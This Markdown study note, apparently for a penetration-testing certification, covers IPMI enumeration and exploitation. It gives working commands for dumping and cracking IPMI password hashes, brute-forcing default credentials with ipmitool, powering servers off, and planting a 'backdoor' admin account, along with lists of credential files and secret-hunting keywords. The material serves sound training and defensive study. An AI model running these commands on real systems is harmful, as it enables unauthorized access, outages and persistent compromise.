```markdown
---
tags:
  - cpts
  - penetration-testing
  - ipmi-enumeration
date: "2023-10-09"
status: complete
difficulty: intermediate
---

# IPMI (Intelligent Platform Management Interface) Enumeration

> **🎯 Objective:** Learn how to enumerate and exploit IPMI systems for security testing.

---

## 📋 Overview

IPMI (Intelligent Platform Management Interface) is a set of standardized specifications used for hardware-based host management, system monitoring, and control. It operates independently of the main OS and provides direct hardware-level access to systems.

**Key Concepts:**
- **Port 623**: IPMI over UDP
- **BMC (Baseboard Management Controller)**: Microprocessor that monitors the server
- **Management Console**: Interface for administrators to interact with IPMI

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sU -p623 target
```

### Service-Specific Enumeration
```bash
nmap -sU -p623 --script ipmi-version,ipmi-cipher-zero target
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default Credentials | Unauthorized access | High |
| Weak Passwords | Compromised accounts | Medium |
| Network Exposure | Remote unauthorized access | High |
| No Authentication | Unrestricted access | Critical |

### Misconfiguration Checklist
- [ ] Default credentials enabled
- [ ] Weak passwords in use
- [ ] IPMI accessible from external networks
- [ ] Anonymous access allowed

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Password Hash Extraction
```bash
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS target
run
hashcat -m 7300 ipmi_hashes.txt /usr/share/wordlists/rockyou.txt
```

### Attack Vector 2: Default Credential Access
```bash
for user in admin root ADMIN; do
    for pass in admin password root calvin; do
        ipmitool -I lanplus -H target -U $user -P $pass chassis status
    done
done
```

### Attack Vector 3: Power Management Attacks
```bash
ipmitool -I lanplus -H target -U admin -P pass power off
ipmitool -I lanplus -H target -U admin -P pass power cycle
ipmitool -I lanplus -H target -U admin -P pass power reset
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Create new user account with full privileges
ipmitool -I lanplus -H target -U admin -P pass user set name 3 backdoor
ipmitool -I lanplus -H target -U admin -P pass user set password 3 backdoor_pass
ipmitool -I lanplus -H target -U admin -P pass user priv 3 4
ipmitool -I lanplus -H target -U admin -P pass user enable 3
```

### Persistence & Lateral Movement
```bash
# Enable console access for persistence
ipmitool -I lanplus -H target -U admin -P pass sol activate

# Boot device selection for lateral movement
ipmitool -I lanplus -H target -U admin -P pass chassis bootdev pxe
```

---

## 🗺️ Exam Mental Model

```text
IPMI Enumeration -> Discovery & Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] IPMI Rule of Thumb
> Always test for default credentials and weak passwords before attempting more advanced attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default Credentials | Monitor authentication logs | Change all default passwords |
| Weak Passwords | Use strong password policies | Regularly update passwords |
| Network Exposure | Segment IPMI network traffic | Restrict access to management networks |
| No Authentication | Enable logging and monitoring | Disable anonymous access |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Always check for default credentials and weak passwords.
> 2. Use tools like `ipmitool` and Metasploit for enumeration and exploitation.
> 3. Implement strong security measures to prevent unauthorized access.

---

## 🔗 Related Topics

- [[IPMI Security]]
- [[Network Scanning Techniques]]
- [[Password Cracking]]

---

## 🧪 Practice

- [ ] HTB Room: IPMI
- [ ] CTF Challenge: IPMI Enumeration
- [ ] Reproduce exploit manually without tools
```